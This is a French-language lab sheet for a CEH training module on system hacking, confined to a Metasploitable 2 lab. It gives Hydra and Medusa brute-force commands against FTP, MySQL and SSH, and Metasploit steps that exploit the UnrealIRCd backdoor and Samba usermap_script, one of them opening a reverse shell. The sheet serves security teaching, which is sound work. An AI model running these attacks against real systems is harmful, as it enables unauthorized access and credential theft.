# Jour 06 : System Hacking (mots de passe et accès)

**Durée** : 2h30 · **Niveau** : Intermédiaire · **Module CEH 6**

## Objectifs
- Appliquer le Module 6 (`6.System Hacking.pdf`) et les TP `July 19th 2024 Chapter 4 Notes.txt`, `Practical 1.txt`, `Practical 2.txt`.
- Distinguer attaques de mots de passe en ligne et hors ligne.
- Exploiter un service vulnérable connu (UnrealIRCd, Samba usermap_script) pour obtenir un accès.

## Environnement
Kali (Hydra, Medusa, Metasploit) → Metasploitable 2 du lab uniquement.

## Partie A : cassage de mots de passe (en ligne)
1. Types d'attaques (cours) : en ligne (dictionnaire, bruteforce, hybride, syllabe) vs hors ligne (rainbow table, rubber hose).
2. **FTP (port 21)** :
   ```bash
   hydra -L username.txt -P password.txt ftp://<IP_Metasploitable>
   ```
3. **MySQL (port 3306)** :
   ```bash
   hydra -L username.txt -P password.txt MySQL://<IP_Metasploitable>
   medusa -U username.txt -P password.txt -M mysql -t 4 -v 4 -h <IP_Metasploitable>
   ```
4. **SSH (port 22)** :
   ```bash
   medusa -U username.txt -P password.txt -M ssh -t 3 -h <IP_Metasploitable>
   ```
   Note : liste de mots de passe réaliste sur `weakpass.com` ; réutilise tes constats du jour 4.

## Partie B : obtenir un accès (exploitation)
5. **UnrealIRCd backdoor (port 6667)** (`Practical 1.txt`) :
   ```bash
   sudo nmap -p6667 -sV <IP_Metasploitable>
   sudo msfconsole
   search CVE-2010-2075
   use exploit/unix/irc/unreal_ircd_3281_backdoor
   set RHOSTS <IP_Metasploitable>
   set payload cmd/unix/reverse
   set LHOST <IP_Kali>
   exploit
   ```
6. **Samba usermap_script (ports 139/445)** (`Practical 2.txt`) :
   ```bash
   sudo nmap -sS -p139,445 -sV --script smb-os-discovery.nse <IP_Metasploitable>
   sudo msfconsole
   search cve-2007-2447
   use exploit/multi/samba/usermap_script
   set RHOSTS <IP_Metasploitable>
   exploit
   ```
7. Dans chaque shell obtenu : `id`, `whoami`, `uname -a` — preuve d'accès, rien d'autre.

## Questions
1. Pourquoi une attaque hors ligne (hash dérobé) est-elle généralement plus rapide qu'une attaque en ligne ?
2. Quel est le lien entre une version de service obsolète (jour 4) et une vulnérabilité exploitable (CVE) ?
3. Quelles contre-mesures empêcheraient les deux exploitations de la partie B ?

## Livrable (rapport)
- Résultats Hydra/Medusa (identifiants trouvés, masqués si besoin) avec temps d'exécution.
- Preuve des deux accès obtenus (capture `id`/`whoami`).
- CVE associées à chaque exploitation, avec lien `cvedetails.com`.
- 3 recommandations de durcissement.
- Réponses aux 3 questions.
